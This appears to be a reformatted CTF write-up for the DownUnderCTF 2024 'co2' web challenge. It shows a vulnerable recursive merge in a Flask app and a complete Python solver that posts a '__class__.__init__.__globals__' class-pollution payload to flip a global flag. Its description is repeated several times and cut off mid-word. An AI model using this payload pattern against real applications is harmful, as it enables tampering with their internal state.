# DownUnderCTF 2024

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-09209282A5AD573C`
> Repository: V3innn/ctf-writeups
> Original path: DownUnderCTF 2024/web_co2/README.md
> Source: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/DownUnderCTF%202024/web_co2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** DownUnderCTF 2024
**Difficulty:** 

## Description

We were given a web application made by a group of students and we have been "hired" to test it how safe actually it is. Started by looking at the source code and we saw in the routes.py a flag variable, so we knew that we were on the right path to look for. Some routes that we might want to check them up were: In the utils.py: We can see that in the get_flag function, it does a boolean check too see if the flag == "true" and if it does it returns the flag But how can we change it to true? The data that goes to merge can overwrite values cause of bad implementation, so we can exploit that vulnerability to change the value of the flag value. This vulnerability called Python Prototype Pollutio

## Concept

We were given a web application made by a group of students and we have been "hired" to test it how safe actually it is. Started by looking at the source code and we saw in the routes.py a flag variable, so we knew that we were on the right path to look for. Some routes that we might want to check them up were: In the utils.py: We can see that in the get_flag function, it does a boolean check too see if the flag == "true" and if it does it returns the flag But how can we change it to true? The data that goes to merge can overwrite values cause of bad implementation, so we can exploit that vulnerability to change the value of the flag value. This vulnerability called Python Prototype Pollutio

## Objective

Reproduce the documented solution for DownUnderCTF 2024 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/4 snippets parsed; none executed.

## Indicators

- First look
- First look (command 2)
- Exploit
- Grab the flag

## Tools

burpsuite, python

## Phases

### analysis: First look

We were given a web application made by a group of students and we have been "hired" to test it how safe actually it is. Started by looking at the source code and we saw in the routes.py a flag variable, so we knew that we were on the right path to look for. Some routes that we might want to check them up were: In the utils.py: We can see that in the get_flag function, it does a boolean check too see if the flag == "true" and if it does it returns the flag But how can we change it to true? The d

```python
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200

@app.route("/get_flag")
@login_required
def get_flag():
    if flag == "true":
        return "<REDACTED_FLAG>"
    else:
        return "Nope"
```

**Expected:** returns the flag But how can we change it to true? The data that goes to merge can overwrite values cause of bad implementation, so we can exploit that vulnerability to change the value of the flag value.

### analysis: First look (command 2)

We were given a web application made by a group of students and we have been "hired" to test it how safe actually it is. Started by looking at the source code and we saw in the routes.py a flag variable, so we knew that we were on the right path to look for. Some routes that we might want to check them up were: In the utils.py: We can see that in the get_flag function, it does a boolean check too see if the flag == "true" and if it does it returns the flag But how can we change it to true? The d

```python
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
```

**Expected:** returns the flag But how can we change it to true? The data that goes to merge can overwrite values cause of bad implementation, so we can exploit that vulnerability to change the value of the flag value.

### exploitation: Exploit

In the CTF I did manually with burp and just intercept the request and inject it there the payload, but after the CTF ends I wrote a solver script with the steps of the exploit to automate it to the maxinum. Here it is:

```python
from requests import Session

# setting up the paths of the url
base_url = "https://web-co2-19ca2661836e6d89.2024.ductf.dev"
register_url = base_url + "/register"
login_url = base_url + "/login"
save_feedback_url = base_url + "/save_feedback"
get_flag_url = base_url + "/get_flag"

# prototype pollution payload
payload = {

    "title": "test",
    "content": "test",
    "rating": "1",
    "referred": "vein",
    "__class__": {
        "__init__": {
            "__globals__": {
                "flag": "true"
            }
        }
    }
}

register_user = {
    "username": "vein",
    "password": "vein"
}

with Session() as session:
    # step 1: register a user
    r = session.post(register_url, data=register_user)
    print("Register status:", r.status_code)

    # step 2: login
    login_user = register_user
    r = session.post(login_url, data=login_user)
    print("Login status:", r.status_code)

    # just grab the cookie for the session
    cookies = session.cookies
    print(f"Cookies after login: {cookies}")

    # step 3: submit the payload
    r = session.post(save_feedback_url, json=payload)
    print("Submit payload status:", r.status_code)

    # step 4: get the flag
    r = session.get(get_flag_url)
    print("Get flag status:", r.status_code)
    print("Get flag response:", r.text)
```

### flag_recovery: Grab the flag

And we got the flag!

```bash
┌──(vein㉿vein)-[~/sec/DownUnderCTF_2024]
└─$ python3 exploit.py
Register status: 200
Login status: 200
Cookies after login: ]>
Submit payload status: 200
Get flag status: 200
Get flag response: <REDACTED_FLAG>
```

## Source

- Repository: `V3innn/ctf-writeups`
- Path: `DownUnderCTF 2024/web_co2/README.md`
- Commit: `2c58e3f6450274631e5d4b21e033d7d385a35f78`
- URL: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/DownUnderCTF%202024/web_co2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
